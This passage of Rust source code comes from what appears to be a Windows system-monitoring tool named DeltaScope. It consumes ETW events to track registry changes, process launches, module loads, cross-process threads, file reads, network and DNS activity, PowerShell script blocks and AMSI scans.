        let st = self.shared.lock();
        let mut v: Vec<Actor> = Vec::new();
        for (k, w) in &st.keys {
            if matches(k) {
                for a in &w.0 {
                    if !v.iter().any(|b| b.pid == a.pid && Arc::ptr_eq(&b.image, &a.image)) {
                        v.push(a.clone());
                    } else if let Some(b) = v.iter_mut().find(|b| b.pid == a.pid && Arc::ptr_eq(&b.image, &a.image)) {
                        b.time = b.time.max(a.time);
                    }
                }
            }
        }
        drop(st);
        finish(&mut v, since);
        v
    }

    /// The programs that wrote a value of this name through a key opened before the trace started,
    /// whose name the trace does not know, at or after `since`: they probably made a change to
    /// this value that `key_actors` cannot tie to a program. `part_needed`: only when Windows gave
    /// part of the key's name and it ends `key`; otherwise the value's name is enough.
    pub fn unnamed_actors(&self, key: &str, value: &str, since: u64, part_needed: bool) -> Vec<Actor> {
        let key = normalize_user_key(&self.current_control_set(key), &self.user_sid).to_uppercase();
        let st = self.shared.lock();
        let mut v = unnamed_writers(&st.unnamed, &key, &value.to_uppercase(), part_needed);
        drop(st);
        finish(&mut v, since);
        v
    }

    /// The programs that started this program (`image`, a full path) at or after `since`: the
    /// parents of its processes, the most recent first.
    pub fn launchers(&self, image: &str, since: u64) -> Vec<Actor> {
        let st = self.shared.lock();
        let started: Vec<Process> = st
            .by_pid
            .values()
            .chain(st.history.iter())
            .filter(|p| p.started >= since && p.started != 0 && p.image.eq_ignore_ascii_case(image))
            .cloned()
            .collect();
        let mut v: Vec<Actor> = Vec::new();
        for p in started {
            let parent = match st.by_pid.get(&p.parent) {
                Some(q) if q.started <= p.started => q.image.clone(),
                _ => Arc::from(format!("process {}", p.parent)),
            };
            if !v.iter().any(|a| a.pid == p.parent) {
                v.push(Actor { pid: p.parent, image: parent, time: p.started });
            }
        }
        drop(st);
        finish(&mut v, since);
        v
    }

    /// "HKLM\SYSTEM\CurrentControlSet\…" as the trace names it: "HKLM\SYSTEM\ControlSet001\…".
    fn current_control_set(&self, key: &str) -> String {
        match strip_prefix_ci(key, r"HKLM\SYSTEM\CurrentControlSet") {
            Some(rest) if rest.is_empty() || rest.starts_with('\\') => format!(r"HKLM\SYSTEM\{}{}", self.control_set, rest),
            _ => key.to_string(),
        }
    }

    /// The processes running when the trace started, then every process started since (with
    /// `keep_all`; otherwise only the ones still known).
    pub fn processes(&self) -> Vec<Process> {
        let st = self.shared.lock();
        let mut v: Vec<Process> = st.by_pid.values().filter(|p| p.started == 0).cloned().collect();
        if self.shared.keep_all {
            v.extend(st.history.iter().cloned());
        } else {
            v.extend(st.by_pid.values().filter(|p| p.started != 0).cloned());
        }
        v
    }

    /// Events read so far.
    pub fn event_count(&self) -> u64 {
        self.shared.events.load(Relaxed)
    }

    /// FILETIME of the most recent event read: the trace has seen everything before it.
    pub fn latest(&self) -> u64 {
        self.shared.latest.load(Relaxed)
    }

    /// Whether the command line of every process started is traced.
    pub fn traces_command_lines(&self) -> bool {
        self.kernel.is_some()
    }

    /// Whether PowerShell's script block events, and the antimalware scans, are followed.
    pub fn script_sources(&self) -> (bool, bool) {
        self.script_sources
    }

    /// Notices the live monitor did not take fast enough.
    pub fn notices_lost(&self) -> u64 {
        self.shared.notices_lost.load(Relaxed)
    }

    /// Events Windows could not deliver because the session's buffers were full: (events,
    /// buffers of events). Asked to Windows at most once a second.
    pub fn lost(&self) -> (u64, u64) {
        let mut l = self.lost.lock().unwrap_or_else(|e| e.into_inner());
        if l.0.is_some_and(|t| t.elapsed() < Duration::from_secs(1)) {
            return (l.1, l.2);
        }
        l.0 = Some(Instant::now());
        let session = self.session.load(Relaxed);
        if session != 0 {
            let mut props = Properties::new(&self.name);
            if unsafe { ControlTraceW(CONTROLTRACE_HANDLE { Value: session }, null(), props.as_mut(), EVENT_TRACE_CONTROL_QUERY) } == 0 {
                let p = unsafe { &*props.as_mut() };
                l.1 = p.EventsLost as u64;
                l.2 = p.RealTimeBuffersLost as u64;
            }
        }
        (l.1, l.2)
    }

    /// Ends the session. The events still in its buffers are read first (at most a few seconds).
    pub fn stop(&self) {
        self.stop_events();
        if let Some(k) = &self.kernel {
            k.stop();
        }
    }

    /// The separate kernel command-line logger can take seconds to close on some builds.
    /// Drain the event providers before waiting for it so it cannot extend activity history.
    pub(crate) fn stop_events(&self) {
        let session = self.session.swap(0, Relaxed);
        if session == 0 {
            return;
        }
        let mut props = Properties::new(&self.name);
        unsafe {
            ControlTraceW(CONTROLTRACE_HANDLE { Value: session }, null(), props.as_mut(), EVENT_TRACE_CONTROL_STOP);
        }
        let thread = self.thread.lock().unwrap_or_else(|e| e.into_inner()).take();
        if let Some(t) = thread {
            let deadline = Instant::now() + Duration::from_secs(3);
            while !t.is_finished() && Instant::now() < deadline {
                std::thread::sleep(Duration::from_millis(10));
            }
            if !t.is_finished() {
                let h = self.trace.load(Relaxed);
                if h != INVALID_PROCESSTRACE_HANDLE {
                    unsafe {
                        CloseTrace(PROCESSTRACE_HANDLE { Value: h });
                    }
                }
            }
            let _ = t.join();
        }
    }
}

impl Drop for Tracer {
    fn drop(&mut self) {
        self.stop();
    }
}

/// Keeps the actors at or after `since`, the most recent first.
fn finish(v: &mut Vec<Actor>, since: u64) {
    v.retain(|a| a.time >= since);
    v.sort_by_key(|a| std::cmp::Reverse(a.time));
}

fn key_id(key: &str, value: Option<&str>) -> String {
    match value {
        Some(v) => format!("{}\u{1}{}", key, v).to_uppercase(),
        None => key.to_uppercase(),
    }
}

/// "HKU\<the current user's SID>\…" is the same key as "HKCU\…".
fn normalize_user_key(key: &str, sid: &str) -> String {
    if sid.is_empty() {
        return key.to_string();
    }
    if let Some(rest) = strip_prefix_ci(key, r"HKU\") {
        let (profile, tail) = match rest.find('\\') {
            Some(i) => (&rest[..i], &rest[i..]),
            None => (rest, ""),
        };
        if profile.eq_ignore_ascii_case(sid) {
            return format!("HKCU{}", tail);
        }
        if profile.len() == sid.len() + 8 && starts_with_ci(profile, sid) && ends_with_ci(profile, "_Classes") {
            return format!(r"HKCU\Software\Classes{}", tail);
        }
    }
    key.to_string()
}

// ---------------------------------------------------------------------------------------------
// Session
// ---------------------------------------------------------------------------------------------

/// EVENT_TRACE_PROPERTIES followed by room for the session name, 8-byte aligned.
struct Properties(Vec<u64>);

impl Properties {
    fn new(name: &str) -> Properties {
        let bytes = size_of::<EVENT_TRACE_PROPERTIES>() + (name.encode_utf16().count() + 1) * 2 + 1024;
        let mut v = vec![0u64; bytes.div_ceil(8)];
        let p = v.as_mut_ptr() as *mut EVENT_TRACE_PROPERTIES;
        unsafe {
            (*p).Wnode.BufferSize = (v.len() * 8) as u32;
            (*p).Wnode.Flags = WNODE_FLAG_TRACED_GUID;
            // Time stamps as system time (FILETIME), like the rest of DeltaScope
            (*p).Wnode.ClientContext = 2;
            (*p).LogFileMode = EVENT_TRACE_REAL_TIME_MODE;
            (*p).BufferSize = 64;
            (*p).MinimumBuffers = 32;
            (*p).MaximumBuffers = 256;
            (*p).FlushTimer = 1;
            (*p).LoggerNameOffset = size_of::<EVENT_TRACE_PROPERTIES>() as u32;
        }
        Properties(v)
    }

    fn as_mut(&mut self) -> *mut EVENT_TRACE_PROPERTIES {
        self.0.as_mut_ptr() as *mut EVENT_TRACE_PROPERTIES
    }
}

fn stop_session(name: &str) {
    let mut props = Properties::new(name);
    let wname = wide(name);
    unsafe {
        ControlTraceW(CONTROLTRACE_HANDLE { Value: 0 }, wname.as_ptr(), props.as_mut(), EVENT_TRACE_CONTROL_STOP);
    }
}

/// Sessions are not tied to the process that started them: stop the ones a DeltaScope that ended
/// without stopping its own (a crash, a killed process) left behind.
fn stop_stale_sessions() {
    const MAX: usize = 64;
    let mut bufs: Vec<Properties> = (0..MAX).map(|_| Properties::new(&"x".repeat(1024))).collect();
    let mut ptrs: Vec<*mut EVENT_TRACE_PROPERTIES> = bufs.iter_mut().map(|b| b.as_mut()).collect();
    for b in &mut bufs {
        unsafe {
            let p = b.as_mut();
            (*p).LogFileNameOffset = (*p).LoggerNameOffset + 2048;
        }
    }
    let mut count = 0u32;
    if unsafe { QueryAllTracesW(ptrs.as_mut_ptr(), MAX as u32, &mut count) } != 0 {
        return;
    }
    for p in ptrs.iter().take(count as usize) {
        let name = unsafe {
            let base = *p as *const u8;
            let off = (**p).LoggerNameOffset as usize;
            if off == 0 {
                continue;
            }
            win::from_wide_ptr(base.add(off) as *const u16)
        };
        let Some(pid) = name.strip_prefix(SESSION_PREFIX).and_then(|s| s.split('-').next()).and_then(|s| s.parse::<u32>().ok()) else { continue };
        if pid != std::process::id() && !is_deltascope(pid) {
            stop_session(&name);
        }
    }
}

fn is_deltascope(pid: u32) -> bool {
    process_image(pid).is_some_and(|p| file_name(&p).to_ascii_lowercase().starts_with("deltascope"))
}

fn process_image(pid: u32) -> Option<String> {
    unsafe {
        let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid);
        if h.is_null() {
            return None;
        }
        let mut buf = vec![0u16; 32768];
        let mut len = buf.len() as u32;
        let ok = QueryFullProcessImageNameW(h, 0, buf.as_mut_ptr(), &mut len);
        CloseHandle(h);
        (ok != 0).then(|| String::from_utf16_lossy(&buf[..len as usize]))
    }
}

/// The processes running now (start times unknown: 0).
pub(crate) fn running_processes() -> Vec<Process> {
    let mut out = Vec::new();
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE || snap.is_null() {
            return out;
        }
        let mut e: PROCESSENTRY32W = zeroed();
        e.dwSize = size_of::<PROCESSENTRY32W>() as u32;
        let mut ok = Process32FirstW(snap, &mut e) != 0;
        while ok {
            let name = from_wide(&e.szExeFile);
            let image = match e.th32ProcessID {
                0 => "Idle".to_string(),
                SYSTEM_PID => "System".to_string(),
                pid => process_image(pid).unwrap_or(name),
            };
            out.push(Process {
                pid: e.th32ProcessID,
                parent: e.th32ParentProcessID,
                image: Arc::from(image),
                started: 0,
                exited: None,
            });
            ok = Process32NextW(snap, &mut e) != 0;
        }
        CloseHandle(snap);
    }
    out
}

/// "ControlSet001": the control set Windows booted with (CurrentControlSet is a link to it).
fn current_control_set() -> String {
    let n = win::RegKey::open_path(r"HKLM\SYSTEM\Select")
        .and_then(|k| k.raw("Current"))
        .and_then(|(t, d)| (t == win::REG_DWORD && d.len() >= 4).then(|| u32::from_le_bytes([d[0], d[1], d[2], d[3]])))
        .unwrap_or(1);
    format!("ControlSet{:03}", n)
}

pub(crate) fn current_user_sid() -> Option<String> {
    unsafe {
        let mut token: HANDLE = std::ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token) == 0 {
            return None;
        }
        let mut buf = vec![0u64; 128];
        let mut len = 0u32;
        let ok = GetTokenInformation(token, TokenUser, buf.as_mut_ptr() as *mut c_void, (buf.len() * 8) as u32, &mut len);
        CloseHandle(token);
        if ok == 0 {
            return None;
        }
        let user = &*(buf.as_ptr() as *const TOKEN_USER);
        let mut s: *mut u16 = null_mut();
        if ConvertSidToStringSidW(user.User.Sid, &mut s) == 0 {
            return None;
        }
        let out = win::from_wide_ptr(s);
        LocalFree(s as _);
        Some(out)
    }
}

/// NT device names of the drive letters, longest first: ("\DEVICE\HARDDISKVOLUME3", "C:").
fn device_map() -> Vec<(String, String)> {
    let mut out = Vec::new();
    for letter in b'A'..=b'Z' {
        let drive = format!("{}:", letter as char);
        let mut buf = vec![0u16; 4096];
        let n = unsafe { QueryDosDeviceW(wide(&drive).as_ptr(), buf.as_mut_ptr(), buf.len() as u32) };
        if n == 0 {
            continue;
        }
        let target = from_wide(&buf);
        // SUBST drives point to "\??\C:\folder": their files are reported under the real drive
        if target.is_empty() || target.starts_with(r"\??\") {
            continue;
        }
        out.push((target.to_ascii_uppercase(), drive));
    }
    out.sort_by_key(|d| std::cmp::Reverse(d.0.len()));
    out
}

/// "\Device\HarddiskVolume3\Windows\x.dll" → "C:\Windows\x.dll". Drivers loaded early are named
/// "\SystemRoot\…", or from the root of the system drive ("\Windows\…").
fn dos_path(nt: &str, devices: &[(String, String)]) -> String {
    if let Some(rest) = nt.strip_prefix(r"\??\") {
        return rest.to_string();
    }
    if let Some(rest) = strip_prefix_ci(nt, r"\SystemRoot\") {
        return format!(r"{}\{}", win::windows_dir(), rest);
    }
    for (dev, drive) in devices {
        if nt.len() >= dev.len()
            && nt.as_bytes()[..dev.len()].eq_ignore_ascii_case(dev.as_bytes())
            && (nt.len() == dev.len() || nt.as_bytes()[dev.len()] == b'\\')
        {
            let rest = &nt[dev.len()..];
            return if rest.is_empty() { format!("{}\\", drive) } else { format!("{}{}", drive, rest) };
        }
    }
    if let Some(rest) = strip_prefix_ci(nt, r"\Device\Mup\") {
        return format!(r"\\{}", rest);
    }
    if nt.starts_with('\\') && !nt.starts_with(r"\\") && !starts_with_ci(nt, r"\Device\") {
        let drive = win::windows_dir().get(..2).unwrap_or("C:");
        return format!("{}{}", drive, nt);
    }
    nt.to_string()
}

/// "\REGISTRY\MACHINE\SOFTWARE\x" → "HKLM\SOFTWARE\x", the current user's hive → "HKCU\…".
fn reg_path(nt: &str, user_sid: &str) -> Option<String> {
    let rest = strip_prefix_ci(nt, r"\REGISTRY\")?;
    if let Some(r) = strip_prefix_ci(rest, "MACHINE") {
        if r.is_empty() || r.starts_with('\\') {
            return Some(format!("HKLM{}", r));
        }
    }
    let r = strip_prefix_ci(rest, "USER")?;
    if r.is_empty() {
        return Some("HKU".into());
    }
    let r = r.strip_prefix('\\')?;
    Some(normalize_user_key(&format!(r"HKU\{}", r), user_sid))
}

fn strip_prefix_ci<'a>(s: &'a str, prefix: &str) -> Option<&'a str> {
    (s.len() >= prefix.len() && s.as_bytes()[..prefix.len()].eq_ignore_ascii_case(prefix.as_bytes()))
        .then(|| &s[prefix.len()..])
}

fn starts_with_ci(s: &str, prefix: &str) -> bool {
    strip_prefix_ci(s, prefix).is_some()
}

fn ends_with_ci(s: &str, suffix: &str) -> bool {
    s.len() >= suffix.len() && s.as_bytes()[s.len() - suffix.len()..].eq_ignore_ascii_case(suffix.as_bytes())
}

// ---------------------------------------------------------------------------------------------
// Consumer
// ---------------------------------------------------------------------------------------------

/// Lives on the thread that reads the session (ProcessTrace calls back on that thread only).
struct Consumer {
    activity: Option<crate::activity::Tap>,
    shared: Arc<Shared>,
    devices: Vec<(String, String)>,
    user_sid: String,
    /// Decoding schemas by (provider, event id, version).
    schemas: RefCell<HashMap<SchemaId, Option<Arc<Schema>>>>,
    key_names: RefCell<KeyNames>,
    // FileObject -> opening PID, UTC, fixed identifier label. Never store file data.
    id_files: RefCell<HashMap<u64, (u32, u64, Access)>>,
    identifiers: bool,
    alerts: Alerts,
    machine: String,
    // Throttle notifications only. Every observation goes to the bounded history.
    last_alert: RefCell<HashMap<(u32, u64, crate::id_access::Outcome), u64>>,
    dump: Option<RefCell<Dump>>,
    own_pid: u32,
    net: Option<Arc<NetWatch>>,
    /// The program of each process ID, for the frequent events (network, loads, reads, threads),
    /// cleared when a process starts or ends
    images: RefCell<HashMap<u32, Arc<str>>>,
    /// The processes started, for the live monitor
    procs: Option<Arc<crate::proclog::ProcLog>>,
    /// File key → name of the open file
    names: RefCell<HashMap<u64, FileName>>,
    /// The file names of the DLLs in System32, lower case (when the loads are followed)
    windows_dlls: HashSet<Box<str>>,
    /// The program named for the drivers
    kernel_program: Arc<str>,
    /// The DLLs and drivers loaded, for the live monitor
    loads: Option<Arc<LoadLog>>,
    /// Which threads started in another process deserve a look, when they are followed
    threads: Option<RefCell<ThreadFilter>>,
    /// The files read, for the live monitor
    reads: Option<Arc<ReadLog>>,
    /// Whether the reads of each process are kept, for this version of the program filter
    read_pids: RefCell<(u64, HashMap<u32, bool>)>,
    /// The scripts run, for the live monitor
    scripts: Option<Arc<ScriptLog>>,
    /// PowerShell's script blocks in several parts
    parts: RefCell<Parts>,
    /// Where what deserves a look goes
    notices: Option<crossbeam_channel::Sender<Notice>>,
}

/// What reads the events of a session.
trait Handler {
    fn handle(&self, rec: &EVENT_RECORD);
}

impl Handler for Consumer {
    fn handle(&self, rec: &EVENT_RECORD) {
        Consumer::handle(self, rec)
    }
}

/// (provider, event id, version)
type SchemaId = (u8, u16, u8);

fn consume<T: Handler>(name: String, consumer: T, handle_out: Arc<AtomicU64>, opened: crossbeam_channel::Sender<bool>) {
    let ctx = Box::into_raw(Box::new(consumer));
    let mut wname = wide(&name);
    unsafe {
        let mut log: EVENT_TRACE_LOGFILEW = zeroed();
        log.LoggerName = wname.as_mut_ptr();
        log.Anonymous1.ProcessTraceMode = PROCESS_TRACE_MODE_REAL_TIME | PROCESS_TRACE_MODE_EVENT_RECORD;
        log.Anonymous2.EventRecordCallback = Some(on_event::<T>);
        log.Context = ctx as *mut c_void;
        let h = OpenTraceW(&mut log);
        if h.Value == INVALID_PROCESSTRACE_HANDLE {
            let _ = opened.send(false);
            drop(Box::from_raw(ctx));
            return;
        }
        handle_out.store(h.Value, Relaxed);
        let _ = opened.send(true);
        ProcessTrace(&h, 1, null(), null());
        CloseTrace(h);
        handle_out.store(INVALID_PROCESSTRACE_HANDLE, Relaxed);
        drop(Box::from_raw(ctx));
    }
}

unsafe extern "system" fn on_event<T: Handler>(rec: *mut EVENT_RECORD) {
    if rec.is_null() || (*rec).UserContext.is_null() {
        return;
    }
    let ctx = &*((*rec).UserContext as *const T);
    let rec = &*rec;
    // A panic must not unwind into Windows
    let _ = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| ctx.handle(rec)));
}

fn guid_eq(a: &GUID, b: &GUID) -> bool {
    a.data1 == b.data1 && a.data2 == b.data2 && a.data3 == b.data3 && a.data4 == b.data4
}

/// The first 4 bytes of an event's data, as a number.
fn first_u32(rec: &EVENT_RECORD) -> Option<u32> {
    if rec.UserData.is_null() || rec.UserDataLength < 4 {
        return None;
    }
    let mut b = [0u8; 4];
    unsafe { std::ptr::copy_nonoverlapping(rec.UserData as *const u8, b.as_mut_ptr(), 4) };
    Some(u32::from_le_bytes(b))
}

impl Consumer {
    fn handle(&self, rec: &EVENT_RECORD) {
        let h = &rec.EventHeader;
        let provider = if guid_eq(&h.ProviderId, &FILE_PROVIDER) {
            1
        } else if guid_eq(&h.ProviderId, &REGISTRY_PROVIDER) {
            2
        } else if guid_eq(&h.ProviderId, &PROCESS_PROVIDER) {
            3
        } else if guid_eq(&h.ProviderId, &NETWORK_PROVIDER) {
            4
        } else if guid_eq(&h.ProviderId, &DNS_PROVIDER) {
            5
        } else if guid_eq(&h.ProviderId, &POWERSHELL_PROVIDER) {
            6
        } else if guid_eq(&h.ProviderId, &AMSI_PROVIDER) {
            7
        } else if guid_eq(&h.ProviderId, &WMI_PROVIDER) && self.identifiers {
            8
        } else {
            return;
        };
        let id = h.EventDescriptor.Id;
        let wanted = (matches!((provider, id), (1, 10 | 11 | 15 | 16 | 26 | 27 | 30) | (2, 1 | 2 | 3 | 5 | 6 | 7 | 9 | 10 | 15) | (3, 1 | 2 | 3 | 5))
            || (provider == 1 && self.identifiers && id == 12)
            || (provider == 4 && NETWORK_EVENTS.contains(&id))
            || (provider == 5 && DNS_EVENTS.contains(&id))
            || (provider == 6 && POWERSHELL_EVENTS.contains(&id))
            || (provider == 7 && AMSI_EVENTS.contains(&id))
            || (provider == 8 && matches!(id, 11 | 5858)))
            // DeltaScope opens every key when it takes a snapshot of the registry
            && !(provider == 2 && matches!(id, 2 | 7 | 9 | 10) && h.ProcessId == self.own_pid)
            // Reads: not DeltaScope's own (its checks and copies), nor those of System (the cache)
            && !(provider == 1 && id == 15 && (h.ProcessId == self.own_pid || h.ProcessId <= SYSTEM_PID))
            // The threads a process starts in itself, by far the most: its first field is the
            // process the thread starts in, the header's the one that starts it
            && !(provider == 3 && id == 3 && first_u32(rec) == Some(h.ProcessId));
        self.shared.events.fetch_add(1, Relaxed);
        let time = h.TimeStamp as u64;
        self.shared.latest.fetch_max(time, Relaxed);
        if !wanted {
            return;
        }
        let Some(schema) = self.schema(provider, rec) else { return };
        let data = if rec.UserData.is_null() || rec.UserDataLength == 0 {
            &[][..]
        } else {
            unsafe { std::slice::from_raw_parts(rec.UserData as *const u8, rec.UserDataLength as usize) }
        };
        let ptr = if h.Flags as u32 & EVENT_HEADER_FLAG_32_BIT_HEADER != 0 { 4 } else { 8 };
        let f = Fields::decode(&schema, data, ptr);
        let pid = h.ProcessId;
        match provider {
            1 => self.on_file(id, &f, pid, time),
            2 => self.on_registry(id, &f, pid, time),
            3 => match id {
                3 => self.on_thread(&f, pid, time),
                5 => self.on_image(&f, time),
                _ => self.on_process(id, &f, time),
            },
            4 => self.on_network(id, &f, time),
            5 => self.on_dns(id, &f, pid, time),
            6 => self.on_powershell(&f, pid, time),
            7 => self.on_amsi(&f, pid, time),
            8 => self.on_wmi(&f, id, time),
            _ => {}
        }
    }

    /// The program of a process, for the frequent events.
    fn cached_image(&self, pid: u32) -> Arc<str> {
        if let Some(i) = self.images.borrow().get(&pid) {
            return i.clone();
        }
        let image = if pid == u32::MAX { Arc::from("Unknown program") } else { self.image(&self.shared.lock(), pid) };
        // A process not known yet is looked for again at its next event
        if !image.starts_with("process ") {
            let mut c = self.images.borrow_mut();
            if c.len() >= 20_000 {
                c.clear();
            }
            c.insert(pid, image.clone());
        }
        image
    }

    /// Hands a notice to the live monitor; counted as lost when it does not keep up.
    fn notice(&self, n: Notice) {
        let Some(tx) = &self.notices else { return };
        if tx.len() >= MAX_NOTICES || tx.send(n).is_err() {
            self.shared.notices_lost.fetch_add(1, Relaxed);
        }
    }

    /// A DLL, program or driver loaded (ImageLoad).
    fn on_image(&self, f: &Fields, time: u64) {
        let Some(log) = &self.loads else { return };
        let (Some(pid), Some(name)) = (f.num("ProcessID"), f.text("ImageName")) else { return };
        let pid = pid as u32;
        // DeltaScope's own (the signature checks load DLLs)
        if pid == self.own_pid {
            return;
        }
        // Drivers are loaded into the kernel: process 0
        let driver = pid == 0;
        let path = dos_path(&name, &self.devices);
        let program = if driver { self.kernel_program.clone() } else { self.cached_image(pid) };
        let (base, size) = (f.num("ImageBase").unwrap_or(0), f.num("ImageSize").unwrap_or(0));
        let reason = |p: &str| if driver { Some(crate::loads::DRIVER_REASON) } else { crate::loads::dll_reason(p, &self.windows_dlls) };
        if let Some(a) = &self.activity {
            a.send(pid, time, crate::activity::Kind::Module(path.clone()), 0, 0);
        }
        let added = log.add(pid, &program, &path, base, size, time, driver, reason);
        if !added.first {
            return;
        }
        match (driver, added.reason) {
            (true, _) => self.notice(Notice::Driver { path: Arc::from(path), time }),
            (false, Some(reason)) => self.notice(Notice::Dll { pid, program, path: Arc::from(path), reason, time }),
            (false, None) => {}
        }
    }

    /// A thread started by a process (`creator`, the header's) in another one (ThreadStart).
    fn on_thread(&self, f: &Fields, creator: u32, time: u64) {
        let Some(filter) = &self.threads else { return };
        let Some(target) = f.num("ProcessID").map(|p| p as u32) else { return };
        if creator == target || creator <= SYSTEM_PID || target <= SYSTEM_PID {
            return;
        }
        let target_image = self.cached_image(target);
        let creator_image = self.cached_image(creator);
        let known = !target_image.starts_with("process ");
        if !filter.borrow_mut().deserves_a_look(creator, target, self.own_pid, &creator_image, known) {
            return;
        }
        // Where the program asked the thread to start; the kernel's address is a wrapper of ntdll
        let start = f.num("Win32StartAddr").filter(|&a| a != 0).or_else(|| f.num("StartAddr")).unwrap_or(0);
        let thread = f.num("ThreadID").unwrap_or(0) as u32;
        if let Some(a) = &self.activity {
            a.send(creator, time, crate::activity::Kind::Thread { peer: target, incoming: false }, 0, 0);
            a.send(target, time, crate::activity::Kind::Thread { peer: creator, incoming: true }, 0, 0);
        }
        self.notice(Notice::Thread { creator, creator_image, target, target_image, thread, start, time });
    }

    fn on_id_file_open(&self, f: &Fields, pid: u32, time: u64) {
        let Some(object) = f.num("FileObject").filter(|v| *v != 0) else { return };
        // Always invalidate before reusing a file object, including non-candidates.
        self.id_files.borrow_mut().remove(&object);
        if pid <= SYSTEM_PID || pid == self.own_pid || pid == u32::MAX {
            return;
        }
        let Some(mut access) = f.text_ref("FileName").and_then(Access::file) else { return };
        let mut files = self.id_files.borrow_mut();
        if files.len() >= 4096 {
            files.clear();
        }
        files.insert(object, (pid, time, access.clone()));
        drop(files);
        access.source = crate::id_access::Source::FileOpen;
        self.identifier(pid, time, access);
    }

    /// A file read: kept when its program is one the user chose, or the file is sensitive.
    fn on_read(&self, f: &Fields, pid: u32, time: u64) {
        let Some(log) = &self.reads else { return };
        let names = self.names.borrow();
        let name = f.num("FileKey").and_then(|key| names.get(&key));
        if self.identifiers {
            let access = match name {
                Some(n) => Access::file(&n.upper),
                None => f.num("FileObject").and_then(|object| {
                    let files = self.id_files.borrow();
                    let (owner, opened, access) = files.get(&object)?;
                    (*owner == pid && time.checked_sub(*opened)? <= 60 * 10_000_000).then(|| access.clone())
                }),
            };
            if let Some(access) = access {
                self.identifier(pid, time, access);
            }
        }
        let Some(n) = name else { return };
        let (upper, path, kind) = (n.upper.clone(), n.path.clone().unwrap_or_else(|| n.upper.clone()), n.kind);
        drop(names);
        if kind.is_none() && !self.reads_kept(log, pid) {
            return;
        }
        let program = self.cached_image(pid);
        if log.add(pid, &program, &path, &upper, f.num("IOSize").unwrap_or(0), time, kind) {
            if let Some(kind) = kind {
                self.notice(Notice::Read { pid, program, path, kind, time });
            }
        }
    }

    /// Whether the reads of this process are kept (the program filter shows it).
    fn reads_kept(&self, log: &ReadLog, pid: u32) -> bool {
        let version = log.programs_version();
        {
            let c = self.read_pids.borrow();
            if let Some(&k) = c.1.get(&pid).filter(|_| c.0 == version) {
                return k;
            }
        }
        let image = self.cached_image(pid);
        let keep = log.keeps(&image, pid);
        let mut c = self.read_pids.borrow_mut();
        if c.0 != version || c.1.len() >= 20_000 {
            *c = (version, HashMap::new());
        }
        // A process not known yet is looked at again at its next read
        if !image.starts_with("process ") {
            c.1.insert(pid, keep);
        }
        keep
    }

    /// A script block PowerShell runs (or part of one).
    fn on_powershell(&self, f: &Fields, pid: u32, time: u64) {
        let Some(log) = &self.scripts else { return };
        let (Some(text), Some(id)) = (f.text("ScriptBlockText"), f.text("ScriptBlockId")) else { return };
        let number = f.num("MessageNumber").unwrap_or(1) as u32;
        let total = f.num("MessageTotal").unwrap_or(1) as u32;
        let Some((text, first)) = self.parts.borrow_mut().add(pid, &id, number, total, text, time) else { return };
        if text.trim().is_empty() {
            return;
        }
        let program = self.cached_image(pid);
        let file = f.text("Path").unwrap_or_default();
        let size = text.encode_utf16().count() as u64 * 2;
        let seen = Seen {
            pid,
            program: &program,
            time: first,
            language: "PowerShell",
            source: crate::scripts::SCRIPT_BLOCK,
            file: &file,
            content: Content::Text(text),
            size,
            malicious: false,
        };
        if let Some(s) = log.add(seen) {
            self.notice(Notice::Script(s));
        }
    }

    /// What an antimalware scan saw (AMSI).
    fn on_amsi(&self, f: &Fields, pid: u32, time: u64) {
        let Some(log) = &self.scripts else { return };
        let Some(bytes) = f.bytes("content").filter(|b| !b.is_empty()) else { return };
        let app = f.text("appname").unwrap_or_default();
        let language = crate::scripts::amsi_language(&app);
        let content = crate::scripts::amsi_content(bytes, language);
        if matches!(&content, Content::Text(t) if t.trim().is_empty()) {
            return;
        }
        let program = self.cached_image(pid);
        let file = f.text("contentname").unwrap_or_default();
        let seen = Seen {
            pid,
            program: &program,
            time,
            language,
            source: crate::scripts::AMSI,
            file: &file,
            content,
            size: f.num("originalsize").unwrap_or(bytes.len() as u64),
            malicious: f.num("scanResult").is_some_and(crate::scripts::amsi_malicious),
        };
        if let Some(s) = log.add(seen) {
            self.notice(Notice::Script(s));
        }
    }

    fn on_network(&self, id: u16, f: &Fields, time: u64) {
        let Some(net) = &self.net else { return };
        let Some(pid) = f.num("PID") else { return };
        let pid = pid as u32;
        let v6 = matches!(id, 26..=31 | 58 | 59);
        let addr = |name: &str| -> Option<IpAddr> {
            if v6 {
                let b: [u8; 16] = f.bytes(name)?.try_into().ok()?;
                Some(IpAddr::V6(Ipv6Addr::from(b)))
            } else {
                // Network byte order: the first byte in memory is the first number
                Some(IpAddr::V4(Ipv4Addr::from((f.num(name)? as u32).to_le_bytes())))
            }
        };
        // Network byte order too
        let port = |name: &str| f.num(name).map(|p| (p as u16).swap_bytes());
        let (Some(d), Some(s), Some(dp), Some(sp)) = (addr("daddr"), addr("saddr"), port("dport"), port("sport")) else { return };
        if matches!(id, 13 | 29) {
            net.disconnect(pid, (s, sp), (d, dp), time);
            return;
        }
        let image = self.cached_image(pid);
        match id {
            12 | 28 => net.connection(pid, &image, (s, sp), (d, dp), false, time),
            15 | 31 => net.connection(pid, &image, (s, sp), (d, dp), true, time),
            _ => {
                let proto = if matches!(id, 42 | 43 | 58 | 59) { Proto::Udp } else { Proto::Tcp };
                let sent = matches!(id, 10 | 26 | 42 | 58);
                net.packet(pid, &image, proto, sent, (s, sp), (d, dp), f.num("size").unwrap_or(0), time);
            }
        }
    }

    fn on_dns(&self, id: u16, f: &Fields, pid: u32, time: u64) {
        let Some(net) = &self.net else { return };
        let Some(name) = f.text("QueryName") else { return };
        let results = f.text("QueryResults").unwrap_or_default();
        if id == 3008 {
            let image = self.cached_image(pid);
            net.lookup(pid, &image, &name, f.num("QueryStatus").unwrap_or(0) as u32, &results, time);
        } else {
            net.names_found(&name, &results);
        }
    }

    fn schema(&self, provider: u8, rec: &EVENT_RECORD) -> Option<Arc<Schema>> {
        let d = &rec.EventHeader.EventDescriptor;
        let key = (provider, d.Id, d.Version);
        if let Some(s) = self.schemas.borrow().get(&key) {
            return s.clone();
        }
        let s = unsafe { event_info(rec) }.map(|mut schema| {
            if provider == 2 && matches!(d.Id, 7 | 9 | 10) {
                // Metadata is enough. Never decode the provider's optional value data.
                if let Some(i) = schema
                    .fields
                    .iter()
